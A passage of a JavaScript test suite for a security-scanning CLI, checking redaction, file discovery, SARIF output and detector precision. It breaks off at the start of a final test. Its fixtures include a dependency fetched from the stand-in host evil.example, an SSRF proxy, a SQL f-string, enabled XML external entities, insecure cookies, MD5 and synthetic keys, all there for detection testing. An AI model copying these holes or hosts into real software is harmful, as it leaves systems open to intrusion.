/**
 * CI Contract & Architecture Invariant Tests
 * ==========================================
 *
 * Verifies cross-command contracts introduced/hardened in Track 2:
 *   1. Non-interactive `--json` commands emit clean parseable JSON on stdout
 *   2. Secret redaction (`cli/core/output/redact.js`) holds across JSON + line masking
 *   3. Shared scanner & discovery (`cli/core/scanner.js`) honors ignores & symlinks
 *   4. Unified score history (`cli/utils/score-history.js`) persists & never throws
 *   5. All 28 `BUILT_IN_AGENTS` resolve cleanly in `ScoringEngine` + clean CLI↔USAGE sync
 */

import { describe, it, before, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import { execFile, execFileSync, spawnSync } from 'node:child_process';
import { promisify } from 'node:util';

const execFileAsync = promisify(execFile);
import { fileURLToPath } from 'node:url';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, '..', '..');
const CLI_ENTRY = path.join(ROOT, 'cli', 'bin', 'praxis.js');

let prevResultsDir;
let isolatedResultsDir;
before(() => {
  prevResultsDir = process.env.PRAXIS_RESULTS_DIR;
  isolatedResultsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-contracts-results-'));
  process.env.PRAXIS_RESULTS_DIR = isolatedResultsDir;
});
after(() => {
  if (prevResultsDir === undefined) delete process.env.PRAXIS_RESULTS_DIR;
  else process.env.PRAXIS_RESULTS_DIR = prevResultsDir;
  fs.rmSync(isolatedResultsDir, { recursive: true, force: true });
});

function makeTempProject(withSecret = false) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-contracts-'));
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'contract-fixture', version: '1.0.0' }));
  const synthKey = 'AKIA' + 'IOSFODNN7EXAMPLE9';
  if (withSecret) {
    fs.writeFileSync(path.join(dir, 'app.js'), `const awsKey = "${synthKey}";\nexport default awsKey;\n`);
  } else {
    fs.writeFileSync(path.join(dir, 'app.js'), 'export const ok = true;\n');
  }
  return { dir, synthKey };
}

function runCliJson(args, cwd = ROOT) {
  const res = spawnSync(process.execPath, [CLI_ENTRY, ...args], {
    cwd,
    encoding: 'utf8',
    timeout: 60000,
    maxBuffer: 16 * 1024 * 1024,
  });
  const out = (res.stdout || '').trim();
  assert.ok(out.length > 0, `Expected JSON on stdout for "praxis ${args.join(' ')}" (exit=${res.status}, stderr=${res.stderr})`);
  const parsed = JSON.parse(out);
  return { res, parsed, raw: out };
}

describe('Track 2 — JSON Output Purity Contracts', () => {
  it('all non-interactive --json commands emit valid JSON with redacted secrets', () => {
    const { dir, synthKey } = makeTempProject(true);
    try {
      const invocations = [
        ['scan', 'full', dir, '--json', '--no-deps', '--no-ai', '--no-cache'],
        ['scan', 'secrets', dir, '--json', '--no-cache'],
        ['scan', 'env', dir, '--json'],
        ['scan', 'ci', dir, '--json', '--no-deps'],
        ['scan', 'ai', dir, '--json', '--no-deps', '--no-ai'],
        ['scan', 'standard', 'owasp-llm', dir, '--json'],
        ['agents', 'audit', dir, '--json'],
        ['agents', 'bom', dir, '--json'],
        ['report', 'benchmark', dir, '--json'],
        ['report', 'legal', dir, '--json'],
        ['rules', 'list', '--json'],
      ];

      for (const args of invocations) {
        const { parsed, raw } = runCliJson(args, dir);
        assert.equal(typeof parsed, 'object', `Expected JSON object for ${args.join(' ')}`);
        assert.notEqual(parsed, null);
        assert.equal(raw.includes(synthKey), false, `Raw synthetic key leaked in "praxis ${args.join(' ')}"`);
      }

      // Unified audit schemaVersion contract (DES-07)
      const auditRes = runCliJson(['scan', 'full', dir, '--json', '--no-deps', '--no-ai', '--no-cache'], dir);
      assert.equal(auditRes.parsed.schemaVersion, 3);
      assert.equal(auditRes.parsed.scanComplete, true);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('praxis scan changed --json emits valid JSON on a git repo', () => {
    const { dir } = makeTempProject(false);
    try {
      execFileSync('git', ['init'], { cwd: dir, stdio: 'pipe' });
      execFileSync('git', ['config', 'user.email', 'test@example.com'], { cwd: dir, stdio: 'pipe' });
      execFileSync('git', ['config', 'user.name', 'Test User'], { cwd: dir, stdio: 'pipe' });
      execFileSync('git', ['add', '.'], { cwd: dir, stdio: 'pipe' });
      execFileSync('git', ['commit', '-m', 'init'], { cwd: dir, stdio: 'pipe' });
      fs.writeFileSync(path.join(dir, 'changed.js'), 'export const x = 1;\n');

      const { parsed } = runCliJson(['scan', 'changed', '--json', '-p', dir], dir);
      assert.equal(parsed.command, 'diff');
      assert.ok(Array.isArray(parsed.changedFiles));
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe('Track 2 — Central Redaction, Scanner & History Modules', async () => {
  const { isSecretFinding, redactSecret, redactFinding, maskLineSecrets } = await import('../core/output/redact.js');
  const { discoverProjectFiles, scanFileSecrets, loadPraxisIgnore } = await import('../core/scanner.js');
  const { appendScoreHistory, loadRawHistory, getScoreTrend, readScoreHistory } = await import('../utils/score-history.js');

  it('redact.js masks secret values and codeContext without altering non-secret findings', () => {
    const rawSecret = 'ghp_' + '1234567890abcdefghijklmnopqr';
    assert.equal(redactSecret(rawSecret), 'ghp***');
    assert.equal(redactSecret(''), '');

    const secretFinding = {
      category: 'secrets',
      rule: 'GitHub PAT',
      file: 'src\\auth.js',
      matched: rawSecret,
      codeContext: [{ line: 1, text: `const token = "${rawSecret}";`, highlight: true }],
    };
    assert.equal(isSecretFinding(secretFinding), true);
    const redacted = redactFinding(secretFinding);
    assert.equal(redacted.file, 'src/auth.js');
    assert.equal(redacted.matched.includes('567890'), false);
    assert.equal(redacted.codeContext[0].text, '[REDACTED]');

    const vulnFinding = { category: 'injection', rule: 'EVAL', file: 'src/a.js', matched: 'eval(x)', codeContext: [{ line: 1, text: 'eval(x);', highlight: true }] };
    assert.equal(isSecretFinding(vulnFinding), false);
    assert.equal(redactFinding(vulnFinding).codeContext[0].text, 'eval(x);');

    const maskedLine = maskLineSecrets(`const tok = "${rawSecret}";`, rawSecret);
    assert.equal(maskedLine.includes('567890'), false);

    // Symbol-bearing passwords must mask even with no raw matched value
    // (upstream pipelines strip `matched` before evidence rendering).
    const symbolLine = maskLineSecrets('- labeled "preliminary_forensic_images.zip" (password: "GlobalTech2024!")', null);
    assert.ok(!symbolLine.includes('GlobalTech2024!'), 'symbol password must be masked');
    assert.ok(!symbolLine.includes('preliminary_forensic'), 'long quoted values must be masked');
    const assignLine = maskLineSecrets('db_password = Sup3rSecret!99', null);
    assert.ok(!assignLine.includes('Sup3rSecret'), 'unquoted assignment RHS must be masked');
    assert.equal(isSecretFinding({ rule: 'AWS Access Key ID' }), true, 'AWS access-key titles must classify as secrets');
    assert.equal(isSecretFinding({ rule: 'GCP Service Account Key' }), true, 'GCP service-account titles must classify as secrets');
    const spaced = maskLineSecrets('password: "correct horse battery staple"', null);
    assert.ok(!spaced.includes('correct horse'), 'space-containing secret must be masked');
    assert.ok(!spaced.includes('""'), 'quoted assignment masking must not leave doubled trailing quotes');
    const pem = maskLineSecrets('-----BEGIN RSA PRIVATE KEY-----', null);
    assert.ok(!pem.includes('BEGIN RSA'), 'PEM private-key header must be redacted');
  });

  it('compliance report renders real f.fix remediation text', async () => {
    const { default: renderCompliance } = await import('../core/output/compliance.js');
    const report = {
      findings: [{ severity: 'high', category: 'secrets', rule: 'OPENAI_API_KEY', cwe: 'CWE-798', file: 'app.js', line: 1, title: 'Hardcoded key', fix: 'Move to environment variables', standards: { 'owasp-llm': ['LLM02'] } }],
      score: 80, grade: 'B', scannedAt: new Date().toISOString(),
    };
    const text = renderCompliance(report);
    assert.ok(text.includes('Move to environment variables'), 'compliance output must use f.fix text');
  });

  it('scanner.js discovers files deterministically, honors .praxisignore, and scans secrets safely', async () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-scanner-test-'));
    try {
      const secretA = 'AKIA' + 'Q9W8E7R6T5Y4U3I2O1P0';
      fs.mkdirSync(path.join(dir, 'ignored_dir'));
      fs.writeFileSync(path.join(dir, '.praxisignore'), 'ignored_dir/\n');
      fs.writeFileSync(path.join(dir, 'ignored_dir', 'skip.js'), `const t = "${secretA}";\n`);
      fs.writeFileSync(path.join(dir, 'a.js'), `const k = "${secretA}";\n`);
      fs.writeFileSync(path.join(dir, 'b.js'), `const k = "${secretA}"; // praxis-ignore\n`);

      assert.deepEqual(loadPraxisIgnore(dir), ['ignored_dir/']);
      const files = await discoverProjectFiles(dir);
      const basenames = files.map(f => path.basename(f));
      assert.equal(basenames.includes('skip.js'), false);
      assert.ok(basenames.includes('a.js'));
      assert.ok(basenames.includes('b.js'));

      const hitsA = scanFileSecrets(path.join(dir, 'a.js'), { file: path.join(dir, 'a.js') });
      const hitsB = scanFileSecrets(path.join(dir, 'b.js'), { file: path.join(dir, 'b.js') });
      assert.ok(hitsA.length >= 1);
      assert.equal(hitsB.length, 0);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('score-history.js appends, caps at 100 entries, computes trend, and degrades safely', () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-history-test-'));
    try {
      const fakeResult = (score, letter) => ({
        score,
        grade: { letter },
        totalFindings: 0,
        totalDepVulns: 0,
        categories: { secrets: { deduction: 0, counts: { critical: 0, high: 0, medium: 0, low: 0 } } },
      });

      appendScoreHistory(dir, fakeResult(70, 'C'));
      appendScoreHistory(dir, fakeResult(85, 'B'));
      const raw = loadRawHistory(dir);
      assert.equal(raw.length, 2);

      const trend = getScoreTrend(dir, 85);
      assert.equal(trend.previousScore, 70);
      assert.equal(trend.diff, 15);
      assert.equal(trend.direction, 'improved');

      const summary = readScoreHistory(dir);
      assert.equal(summary.error, null);
      assert.equal(summary.points.length, 2);

      // Corrupt file degrades gracefully without throwing
      fs.writeFileSync(path.join(dir, '.praxis', 'history.json'), '{not-json');
      assert.deepEqual(loadRawHistory(dir), []);
      assert.equal(getScoreTrend(dir, 80), null);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe('Track 2 — Agent Pool & CLI Docs Synchronization', async () => {
  const { buildOrchestrator } = await import('../agents/index.js');
  const { ScoringEngine, CATEGORIES } = await import('../agents/scoring-engine.js');

  it('every built-in agent exposes metadata and resolves to a ScoringEngine category', () => {
    const orchestrator = buildOrchestrator();
    assert.equal(orchestrator.agents.length, 28);
    const engine = new ScoringEngine();
    for (const instance of orchestrator.agents) {
      assert.ok(instance.name, 'Agent must declare name');
      assert.ok(instance.description, `${instance.name} must declare description`);
      assert.ok(instance.category, `${instance.name} must declare category`);
      const resolved = engine.resolveCategory(instance.category);
      assert.ok(CATEGORIES[resolved], `${instance.name} category "${instance.category}" resolved to unknown category "${resolved}"`);
    }
  });

  it('top-level command groups in cli/bin/praxis.js match docs/USAGE.md and cli/ has no stray .praxis dirs', () => {
    const cliSource = fs.readFileSync(CLI_ENTRY, 'utf8');
    const usageDoc = fs.readFileSync(path.join(ROOT, 'docs', 'USAGE.md'), 'utf8');

    const groupMatches = [...cliSource.matchAll(/^\s*\.command\('([a-z-]+)(?:\s|')/gm)].map(m => m[1]);
    for (const group of ['scan', 'fix', 'agents', 'intel', 'report', 'project', 'rules', 'web', 'vibe', 'score', 'hooks']) {
      assert.ok(groupMatches.includes(group) || cliSource.includes(`.command('${group}')`) || cliSource.includes(`.command('${group} [`), `Missing command group ${group} in praxis.js`);
      assert.ok(usageDoc.includes(group), `docs/USAGE.md must document command "${group}"`);
    }

    const walkForStrayPraxis = (dir) => {
      for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
        if (!entry.isDirectory()) continue;
        const full = path.join(dir, entry.name);
        assert.notEqual(entry.name, '.praxis', `Unexpected .praxis artifact directory under cli/: ${full}`);
        walkForStrayPraxis(full);
      }
    };
    walkForStrayPraxis(path.join(ROOT, 'cli'));
  });
});

describe('Zero-Write Target, Out-Dir & Nested Gitignore Contracts', async () => {
  const { resolveScanDirs } = await import('../core/results-dir.js');
  const { discoverProjectFiles } = await import('../core/scanner.js');

  it('scan full writes zero files inside target repo and saves reports to explicit --out-dir', () => {
    const { dir: target } = makeTempProject(false);
    const outDir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-outdir-'));
    const { stateDir } = resolveScanDirs(target, outDir);
    try {
      const before = fs.readdirSync(target).sort();
      const { parsed } = runCliJson(['scan', 'full', target, '--json', '--no-deps', '--no-ai', '--out-dir', outDir], ROOT);
      const after = fs.readdirSync(target).sort();

      assert.deepEqual(after, before, 'Target repo files must remain completely untouched after scan');
      assert.equal(fs.existsSync(path.join(target, '.praxis')), false);
      assert.equal(fs.existsSync(path.join(target, 'praxis-report.html')), false);
      assert.equal(parsed.resultsDir, outDir);
      assert.ok(fs.existsSync(path.join(outDir, 'praxis-report.html')), 'HTML report written to --out-dir');
      assert.ok(fs.existsSync(path.join(outDir, 'praxis-report.json')), 'JSON report written to --out-dir');
      assert.ok(fs.existsSync(path.join(stateDir, 'history.json')), 'History stored externally in stateDir');
    } finally {
      fs.rmSync(target, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
      fs.rmSync(stateDir, { recursive: true, force: true });
    }
  });

  it('honors nested subproject .gitignore while keeping sensitive credential files scannable', async () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-nested-gi-'));
    try {
      fs.mkdirSync(path.join(dir, 'packages', 'web', 'generated'), { recursive: true });
      fs.writeFileSync(path.join(dir, '.gitignore'), 'dist/\n');
      fs.writeFileSync(path.join(dir, 'packages', 'web', '.gitignore'), 'generated/\n.env\n');
      fs.writeFileSync(path.join(dir, 'packages', 'web', 'index.js'), 'export const x = 1;\n');
      fs.writeFileSync(path.join(dir, 'packages', 'web', 'generated', 'bundle.js'), 'export const y = 2;\n');
      fs.writeFileSync(path.join(dir, 'packages', 'web', '.env'), 'TEST_VAR=placeholder\n');

      const files = (await discoverProjectFiles(dir)).map(f => path.relative(dir, f).replace(/\\/g, '/'));
      assert.ok(files.includes('packages/web/index.js'));
      assert.equal(files.includes('packages/web/generated/bundle.js'), false, 'nested .gitignore dir should be skipped');
      assert.ok(files.includes('packages/web/.env'), 'security-sensitive .env should remain scannable');
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe('Phase A, B & D — Precision, Differential AI/SARIF & Standards Contracts', async () => {
  const { SupplyChainAudit } = await import('../agents/supply-chain-agent.js');
  const { SSRFProber } = await import('../agents/ssrf-prober.js');
  const { PIIComplianceAgent } = await import('../agents/pii-compliance-agent.js');
  const { AgenticSecurityAgent } = await import('../agents/agentic-security-agent.js');
  const { VerifierAgent } = await import('../agents/verifier-agent.js');
  const { scanFileSecrets } = await import('../core/scanner.js');
  const { getAgenticSummary } = await import('../utils/compliance-map.js');
  const { getStandard } = await import('../utils/standards/index.js');

  it('Phase A: eliminates concrete false positives observed across Python/PyPI/dict fixtures while retaining real positives', async () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-phase-a-'));
    try {
      const req = path.join(dir, 'requirements.txt');
      fs.writeFileSync(req, 'httpx>=0.27,<1.0\nhttps://evil.example/pkg.whl\n');
      const stagePy = path.join(dir, 'stage.py');
      fs.writeFileSync(stagePy, 'def _fetch(url: str) -> bytes:\n    return b""\n');
      const ssrfJs = path.join(dir, 'fetch.js');
      fs.writeFileSync(ssrfJs, 'export async function proxy(req) { return fetch(req.query.url); }\n');
      const toolsPy = path.join(dir, 'tools.py');
      fs.writeFileSync(toolsPy, 'TOOLS = {"bloodyad.set_password": "bloodyAD"}\n');
      const servicePy = path.join(dir, 'service.py');
      fs.writeFileSync(servicePy, 'def run(request):\n    return build_cmd(password=request.password)\n');
      const storeJs = path.join(dir, 'store.js');
      fs.writeFileSync(storeJs, 'user.password = req.body.password;\n');
      const proseJs = path.join(dir, 'notes.js');
      fs.writeFileSync(proseJs, '// agent docs discuss admin and permissions conceptually\nconst msg = "agent admin permissions overview";\nagent.role = "admin";\n');

      const scFindings = await new SupplyChainAudit().analyze({ rootPath: dir, files: [req], options: {} });
      const gitDeps = scFindings.filter(f => f.rule === 'GIT_PYTHON_DEP');
      assert.equal(gitDeps.length, 1);
      assert.ok(gitDeps[0].matched.includes('evil.example'));

      const ssrfFindings = await new SSRFProber().analyze({ rootPath: dir, files: [stagePy, ssrfJs], options: {} });
      const fetchFindings = ssrfFindings.filter(f => f.rule === 'SSRF_USER_URL_FETCH');
      assert.equal(fetchFindings.length, 1);
      assert.ok(fetchFindings[0].file.endsWith('fetch.js'));

      const secretFindings = scanFileSecrets(toolsPy);
      assert.equal(secretFindings.some(f => f.patternName === 'Password Assignment'), false);

      const piiFindings = await new PIIComplianceAgent().analyze({ rootPath: dir, files: [servicePy, storeJs], options: {} });
      const pwStore = piiFindings.filter(f => f.rule === 'PII_PLAINTEXT_PASSWORD_STORE');
      assert.equal(pwStore.length, 1);
      assert.ok(pwStore[0].file.endsWith('store.js'));

      const agenticFindings = await new AgenticSecurityAgent().analyze({ rootPath: dir, files: [proseJs], options: {} });
      const esc = agenticFindings.filter(f => f.rule === 'AGENT_ESCALATED_PERMISSIONS');
      assert.equal(esc.length, 1);
      assert.equal(esc[0].line, 3);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('Phase A: VerifierAgent checks medium findings when verifyMedium=true and --exclude-tests excludes tests/', () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-tests-flag-'));
    const outDir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-tests-out-'));
    try {
      fs.mkdirSync(path.join(dir, 'src'), { recursive: true });
      fs.mkdirSync(path.join(dir, 'tests'), { recursive: true });
      fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'test-scope-fixture' }));
      fs.writeFileSync(path.join(dir, 'src', 'app.js'), 'const local = "127.0.0.1";\nexport default local;\n');
      fs.writeFileSync(path.join(dir, 'tests', 'app.test.js'), 'const t = "127.0.0.1";\nexport default t;\n');

      const verifier = new VerifierAgent();
      const verified = verifier.verify([{
        file: path.join(dir, 'src', 'app.js'), line: 1, severity: 'medium', confidence: 'high',
        rule: 'SSRF_INTERNAL_IP', matched: '"127.0.0.1"',
      }], { verifyMedium: true });
      assert.notEqual(verified[0].verified, null);

      const { parsed } = runCliJson(['scan', 'full', dir, '--json', '--no-deps', '--no-ai', '--no-cache', '--exclude-tests', '--out-dir', outDir], ROOT);
      assert.ok(parsed.findings.every(f => !f.file.includes('tests/')));
      assert.ok(parsed.findings.some(f => 'verified' in f), 'verified metadata should be preserved in JSON report');
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
    }
  });

  it('Phase B: --no-ai vs LLM classification produces measurable SARIF & JSON FP reduction even above 50 findings', async () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-phase-b-'));
    const outNoAi = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-b-noai-'));
    const outAi = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-b-ai-'));
    const outApply = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-b-apply-'));
    const mockServer = http.createServer((req, res) => {
      let body = '';
      req.on('data', c => { body += c; });
      req.on('end', () => {
        const parsed = JSON.parse(body || '{}');
        const userText = parsed.messages?.[1]?.content || '';
        const itemsMatch = userText.match(/Findings:\n([\s\S]*)$/);
        const items = itemsMatch ? JSON.parse(itemsMatch[1]) : [];
        const reply = items.map((item, idx) => ({
          id: item.id,
          classification: idx % 2 === 0 ? 'FALSE_POSITIVE' : 'REAL',
          reason: idx % 2 === 0 ? 'Mock LLM verified benign pattern' : 'Mock LLM confirmed issue',
          fix: null,
        }));
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ choices: [{ message: { content: JSON.stringify(reply) } }] }));
      });
    });

    await new Promise(resolve => mockServer.listen(0, '127.0.0.1', resolve));
    const port = mockServer.address().port;

    try {
      fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'phase-b-fixture' }));
      // Generate > 55 findings to verify the old <= 50 silent cutoff is gone.
      // METH-03: SSRF_INTERNAL_IP now requires outbound-URL context, so the
      // fixture uses URL literals (bare bind/config literals no longer fire).
      const lines = Array.from({ length: 60 }, (_, i) => `const ip_${i} = "http://10.0.0.${i + 1}/admin";`).join('\n');
      fs.writeFileSync(path.join(dir, 'ips.js'), lines + '\n');

      const { stdout: noAiSarifRaw } = await execFileAsync(process.execPath, [
        CLI_ENTRY, 'scan', 'full', dir, '--sarif', '--no-deps', '--no-ai', '--no-cache', '--out-dir', outNoAi,
      ], { cwd: ROOT, maxBuffer: 16 * 1024 * 1024 });
      const noAiSarif = JSON.parse(noAiSarifRaw);

      const { stdout: aiSarifRaw } = await execFileAsync(process.execPath, [
        CLI_ENTRY, 'scan', 'full', dir, '--sarif', '--no-deps', '--no-cache',
        '--provider', 'openai', '--model', 'mock-model',
        '--base-url', `http://127.0.0.1:${port}/v1/chat/completions`,
        '--out-dir', outAi,
      ], {
        cwd: ROOT,
        env: { ...process.env, OPENAI_API_KEY: 'sk-test-mock-key-only' },
        maxBuffer: 16 * 1024 * 1024,
      });
      const aiSarif = JSON.parse(aiSarifRaw);
      const aiJson = JSON.parse(fs.readFileSync(path.join(outAi, 'praxis-report.json'), 'utf8'));

      assert.ok(noAiSarif.runs[0].results.length >= 60);
      // METH-02 default (advisory-only): LLM FALSE_POSITIVE verdicts annotate
      // and RETAIN findings — SARIF/score keep them; nothing is suppressed.
      assert.equal(aiSarif.runs[0].results.length, noAiSarif.runs[0].results.length,
        'default advisory mode must retain LLM-judged findings in SARIF (matching --no-ai count)');
      assert.equal(aiJson.aiStats.mode, 'llm');
      assert.ok(aiJson.aiStats.evaluatedCount > 50, 'must classify beyond old 50-finding cutoff');
      assert.ok(aiJson.aiStats.advisoryFalsePositiveCount > 0,
        'default mode must count advisory annotations');
      assert.equal(aiJson.aiStats.suppressedFalsePositiveCount, 0,
        'default mode must not suppress any finding');
      assert.equal((aiJson.aiSuppressedFindings ?? []).length, 0, 'default mode must not record suppressed findings (field omitted when empty)');
      assert.ok(aiJson.findings.some(f => f.aiAdvisory === 'likely_false_positive'),
        'retained findings must carry aiAdvisory metadata');
      assert.ok(aiSarif.runs[0].results.some(r => r.properties?.aiAdvisory === 'likely_false_positive'),
        'advisory metadata must surface in SARIF properties');

      // METH-02 opt-in (--apply-ai-fp): suppression before scoring/SARIF.
      const { stdout: applySarifRaw } = await execFileAsync(process.execPath, [
        CLI_ENTRY, 'scan', 'full', dir, '--sarif', '--no-deps', '--no-cache',
        '--apply-ai-fp',
        '--provider', 'openai', '--model', 'mock-model',
        '--base-url', `http://127.0.0.1:${port}/v1/chat/completions`,
        '--out-dir', outApply,
      ], {
        cwd: ROOT,
        env: { ...process.env, OPENAI_API_KEY: 'sk-test-mock-key-only' },
        maxBuffer: 16 * 1024 * 1024,
      });
      const applySarif = JSON.parse(applySarifRaw);
      const applyJson = JSON.parse(fs.readFileSync(path.join(outApply, 'praxis-report.json'), 'utf8'));
      assert.ok(applySarif.runs[0].results.length < noAiSarif.runs[0].results.length,
        '--apply-ai-fp must reduce active SARIF results vs --no-ai');
      assert.ok(applyJson.aiStats.suppressedFalsePositiveCount > 0);
      assert.equal(applyJson.aiStats.advisoryFalsePositiveCount, 0);
      assert.ok(Array.isArray(applyJson.aiSuppressedFindings) && applyJson.aiSuppressedFindings.length > 0);
    } finally {
      mockServer.close();
      fs.rmSync(dir, { recursive: true, force: true });
      fs.rmSync(outNoAi, { recursive: true, force: true });
      fs.rmSync(outAi, { recursive: true, force: true });
      fs.rmSync(outApply, { recursive: true, force: true });
    }
  });

  it('Phase D: standards, OWASP 2025 tags, and ASI01-ASI10 definitions are current and aligned', () => {
    const agentic = getAgenticSummary([]);
    const byId = Object.fromEntries(agentic.risks.map(r => [r.id, r]));
    assert.equal(byId.ASI04.title, 'Agentic Supply Chain Vulnerabilities');
    assert.equal(byId.ASI05.title, 'Unexpected Code Execution (RCE)');
    assert.equal(byId.ASI06.title, 'Memory & Context Poisoning');
    assert.equal(byId.ASI08.title, 'Cascading Failures');

    const atlas = getStandard('mitre-atlas');
    assert.equal(atlas.version, '2026-04');

    const seedIntel = JSON.parse(fs.readFileSync(path.join(ROOT, 'cli', 'data', 'threat-intel.json'), 'utf8'));
    assert.equal(seedIntel.version, '1.1.0');
    assert.ok(seedIntel.updated.startsWith('2026-12-'));

    // Built-in agent rule tables should no longer emit stale *:2021 OWASP tags
    const agentDir = path.join(ROOT, 'cli', 'agents');
    for (const f of fs.readdirSync(agentDir)) {
      if (!f.endsWith('.js')) continue;
      const content = fs.readFileSync(path.join(agentDir, f), 'utf8');
      assert.equal(/owasp:\s*['"]A\d{2}:2021['"]/.test(content), false, `${f} still contains 2021 OWASP tag`);
    }
  });

  it('Phase C: renowned benchmark CSV+SARIF scorer & SQL/XXE/cookie/crypto/git hardening work offline', async () => {
    const { scoreSarifAgainstOwaspCsv } = await import('../../scripts/benchmark-suite.mjs');
    const { InjectionTester } = await import('../agents/injection-tester.js');
    const { AuthBypassAgent } = await import('../agents/auth-bypass-agent.js');

    const csv = [
      '# header',
      'BenchmarkTest00001,sqli,true,89',
      'BenchmarkTest00002,sqli,false,89',
      'BenchmarkTest00003,hash,true,328',
      'BenchmarkTest00004,hash,false,328',
    ].join('\n');
    const sarif = {
      runs: [{
        results: [
          { ruleId: 'PYTHON_SQL_FSTRING', properties: { cwe: 'CWE-89' }, locations: [{ physicalLocation: { artifactLocation: { uri: 'BenchmarkTest00001.py' } } }] },
          { ruleId: 'WEAK_CRYPTO_MD5', properties: { cwe: 'CWE-328' }, locations: [{ physicalLocation: { artifactLocation: { uri: 'BenchmarkTest00003.py' } } }] },
        ],
      }],
    };
    const scored = scoreSarifAgainstOwaspCsv(csv, sarif);
    assert.equal(scored.overall.tp, 2);
    assert.equal(scored.overall.fp, 0);
    assert.equal(scored.overall.tn, 2);
    assert.equal(scored.overall.fn, 0);
    assert.equal(scored.overall.youdenJ, 100);

    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-phase-c-'));
    try {
      const sqlPy = path.join(dir, 'sql.py');
      fs.writeFileSync(sqlPy, "sql = f'SELECT * FROM u WHERE p = \\'{bar}\\''\nsafe = 'SELECT * FROM u WHERE p = ?'\n");
      const xmlPy = path.join(dir, 'xml.py');
      fs.writeFileSync(xmlPy, 'parser = xml.sax.make_parser()\ndoc = xml.dom.minidom.parseString(bar, parser)\n');
      const xxePy = path.join(dir, 'xxe.py');
      fs.writeFileSync(xxePy, 'parser.setFeature(xml.sax.handler.feature_external_ges, True)\n');
      const cookiePy = path.join(dir, 'cookie.py');
      fs.writeFileSync(cookiePy, "res.set_cookie('c', 'v', secure=True, domain='localhost', httponly=True)\nres.set_cookie('c', 'v', secure=False, httponly=True)\n");
      const hashPy = path.join(dir, 'hash.py');
      fs.writeFileSync(hashPy, "h1 = hashlib.new('md5')\nh2 = hashlib.new('sha256')\n");

      const inj = await new InjectionTester().analyze({ rootPath: dir, files: [sqlPy, xmlPy, xxePy], options: {} });
      assert.ok(inj.some(f => f.rule === 'PYTHON_SQL_FSTRING'));
      assert.equal(inj.some(f => f.rule === 'XXE_PARSER'), false);
      assert.ok(inj.some(f => f.rule === 'XXE_PYTHON_EXTERNAL_ENTITY' && f.file.endsWith('xxe.py')));

      const auth = await new AuthBypassAgent().analyze({ rootPath: dir, files: [cookiePy, hashPy], options: {} });
      const secCookies = auth.filter(f => f.rule === 'COOKIE_NO_SECURE');
      assert.equal(secCookies.length, 1);
      const weakHash = auth.filter(f => f.rule === 'WEAK_CRYPTO_MD5');
      assert.equal(weakHash.length, 1);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('score --json and intel deps --json emit clean redacted JSON without ANSI chrome', () => {
    const clean = makeTempProject(false);
    const secret = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-score-secret-'));
    const emptyDir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-empty-deps-'));
    try {
      const synthAws = 'AKIA' + 'Z7X9K2M4Q8P6R1T3';
      fs.writeFileSync(path.join(secret, 'app.js'), `const awsKey = "${synthAws}";\nexport default awsKey;\n`);

      const cleanScoreOut = execFileSync('node', [CLI_ENTRY, 'score', clean.dir, '--no-deps', '--json'], { encoding: 'utf8' });
      const cleanJson = JSON.parse(cleanScoreOut);
      assert.equal(cleanJson.score, 100);
      assert.equal(cleanJson.grade, 'A');
      assert.equal(cleanJson.mode, 'quick');

      const secretScoreOut = execFileSync('node', [CLI_ENTRY, 'score', secret, '--no-deps', '--json'], { encoding: 'utf8' });
      const secretJson = JSON.parse(secretScoreOut);
      assert.ok(secretJson.counts.secrets >= 1);
      assert.equal(secretScoreOut.includes(synthAws), false, 'raw secret must be redacted in score --json output');

      const depsOut = execFileSync('node', [CLI_ENTRY, 'intel', 'deps', emptyDir, '--json'], { encoding: 'utf8' });
      const depsJson = JSON.parse(depsOut);
      assert.equal(depsJson.packageManager, null);
      assert.deepEqual(depsJson.vulns, []);

      const legacyDepsOut = execFileSync('node', [CLI_ENTRY, 'deps', emptyDir, '--json'], { encoding: 'utf8' });
      const legacyDepsJson = JSON.parse(legacyDepsOut);
      assert.equal(legacyDepsJson.packageManager, null);
    } finally {
      fs.rmSync(clean.dir, { recursive: true, force: true });
      fs.rmSync(secret, { recursive: true, force: true });
      fs.rmSync(emptyDir, { recursive: true, force: true });
    }
  });

  it('AI-REV-01: tracks DeepAnalyzer false_positive suppressions and executes opt-in --review', async () => {
